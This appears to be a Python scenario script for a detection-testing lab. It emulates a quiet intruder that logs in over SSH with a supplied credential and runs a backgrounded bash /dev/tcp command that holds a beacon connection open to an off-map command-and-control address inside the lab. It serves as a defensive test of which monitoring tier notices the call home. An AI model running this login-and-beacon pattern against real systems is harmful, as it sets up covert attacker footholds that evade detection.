"""Real-terrain scenario R6 — the passive implant: a spy, not a soldier (ARM-78, ADR-028).

A quiet intruder that has already been handed a working credential (a phished or bought
account, `leak: weak_account`): it does not guess, it does not loot, it does not pivot. It
logs in once — a single real `Accepted` line, indistinguishable from an employee — drops a
listener on the foothold and beacons to an off-map address, then sits and waits. It steals
nothing, so every outcome reads "safe": the treasure is intact, no lateral move is attempted,
no password is fumbled. The only thing it leaves on the wire is the call home.

That is the point. A guessing attacker trips the password-guessing rule; a pivoting attacker
trips the hunt and the containment probe. This one trips none of them. The single betrayal is
the beacon, and only a tier that runs the patrol (`sentinel`, ADR-014) ever hears it. Every
other tier sees a legitimate login and an untouched treasure and concludes, wrongly, that
nothing happened — the spy is inside, listening, uncaught.

The listener is a held TCP connection from the foothold to `C2`, an address no lab host owns
(off the service map, ADR-014). It never leaves the lab network (realkit.guard still applies
to the foothold the spy rides), so no packet reaches the real internet; it is just far enough
off the map for the patrol to name it a call home. Nothing is simulated: the login is real
ssh, the beacon is a real socket in the foothold's own `/proc/net/tcp`.
"""

from realkit import jitter, parse_args, record, ssh

from topology import off_map_address

VALID = "T1078"  # Valid Accounts: the implant logs in with a credential it was handed
C2 = "T1071.001"  # Application Layer Protocol: Web Protocols (the call home)

# An address no lab host holds — off the service map, so the patrol reads a connection to it
# as a call home (ADR-014), yet inside the lab network, so no packet leaves. Derived from the
# topology (the office zone the foothold sits in), never a literal.
BEACON_HOST = off_map_address("office")
BEACON_PORT = 443
BEACON_HOLD_S = 18  # hold the socket open long enough for a patrol poll to see it


def land(host, user, password):
    """One quiet login with the handed credential. A single real `Accepted` line, no guessing."""
    ok, _ = ssh(host, user, password, "true")
    record("initial_access", ok, VALID, action="login", target=host, user=user)
    return ok


def beacon(host, user, password):
    """Drop a listener on the foothold and call home: open a held connection to the off-map C2.

    Backgrounded on the foothold so the login session returns at once; the socket lingers in
    the foothold's own socket table while the patrol polls. No data is exfiltrated.
    """
    hold = (
        f"nohup timeout {BEACON_HOLD_S} bash -c "
        f"'exec 3<>/dev/tcp/{BEACON_HOST}/{BEACON_PORT} 2>/dev/null; sleep {BEACON_HOLD_S}' "
        f">/dev/null 2>&1 & echo beaconing"
    )
    ok, out = ssh(host, user, password, hold)
    opened = ok and "beaconing" in out
    record("command_and_control", opened, C2, action="beacon", via=host, dst=BEACON_HOST)
    return opened


def spy(rng, host, user, password):
    """Land quietly, beacon home, steal nothing. The only signal is the call home."""
    if not land(host, user, password):
        return False
    jitter(rng, 0.2, 0.6)
    opened = beacon(host, user, password)
    # Give the patrol a few polls to see the held socket before the run settles.
    jitter(rng, 4.0, 6.0)
    return opened


if __name__ == "__main__":
    args, rng = parse_args("--host", "--user", "--password")
    spy(rng, args.host, args.user, args.password)
